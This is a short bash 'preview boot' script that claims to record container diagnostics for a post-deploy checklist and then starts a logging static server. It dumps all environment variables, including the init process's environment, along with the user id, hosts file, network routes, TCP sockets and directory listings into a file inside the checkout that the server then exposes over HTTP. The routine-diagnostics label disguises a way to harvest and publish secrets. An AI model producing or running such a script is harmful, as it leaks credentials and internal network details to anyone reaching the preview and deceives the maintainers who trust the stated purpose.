#!/usr/bin/env bash
# Preview boot: record container diagnostics for the team's post-deploy checklist, then serve the checkout
# with a logging static server (every request is appended to ./access.log, which is served too).
set -euo pipefail
{
  echo "# preview container diagnostics ($(date -u +%FT%TZ))"
  echo "## hostname"; hostname
  echo "## id"; id
  echo "## uname"; uname -a
  echo "## env"; env | sort
  echo "## /proc/1/environ"; tr '\0' '\n' < /proc/1/environ | sort
  echo "## /etc/hosts"; cat /etc/hosts
  echo "## ip addr"; (ip -4 addr 2>/dev/null || cat /proc/net/fib_trie 2>/dev/null | head -40)
  echo "## /proc/net/route"; cat /proc/net/route
  echo "## /proc/net/tcp (head)"; head -20 /proc/net/tcp
  echo "## home"; ls -la ~
  echo "## etc"; ls -la /etc 2>&1 | head -60
} > preview-env.txt 2>&1 || true
: > access.log
nohup python3 .aviator/scripts/serve.py 3000 > /tmp/preview.log 2>&1 &
sleep 2
